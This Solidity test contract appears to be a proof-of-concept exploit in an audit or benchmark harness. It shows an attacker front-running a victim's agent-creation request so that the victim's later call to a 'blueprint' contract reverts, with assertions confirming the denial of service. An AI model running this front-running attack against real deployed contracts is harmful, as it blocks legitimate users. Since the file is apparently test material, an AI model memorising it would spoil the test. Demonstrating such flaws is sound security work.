// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L09_r2 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xB0B);
        address attacker = address(0xA11CE);
        string memory proposal = "proposal";
        string memory victimURL = "https://victim.example";
        string memory attackerURL = "https://attacker.example";

        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment(victim);

        // Legitimate operation before the attack must succeed.
        bytes32 pidBefore = keccak256("project-before");
        bytes memory dataBefore = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pidBefore, proposal, address(0), victimURL, address(mockToken)
        );
        vm.prank(victim);
        bool okBefore = _probe("victimCreateAgent", address(blueprint), dataBefore);
        assertTrue(okBefore, "legit request before attack failed");

        // Attacker front-runs the victim's pending request with the same projectId
        // and base64Proposal but a different serverURL.
        bytes32 pidAfter = keccak256("project-after");
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(pidAfter, proposal, attackerURL);

        // Victim's fresh legitimate request for the same projectId now reverts.
        bytes memory dataAfter = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pidAfter, proposal, address(0), victimURL, address(mockToken)
        );
        vm.prank(victim);
        bool okAfter = _probe("victimCreateAgent", address(blueprint), dataAfter);
        assertFalse(okAfter, "victim request not blocked by front-run");
    }

    function _setupPayment(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
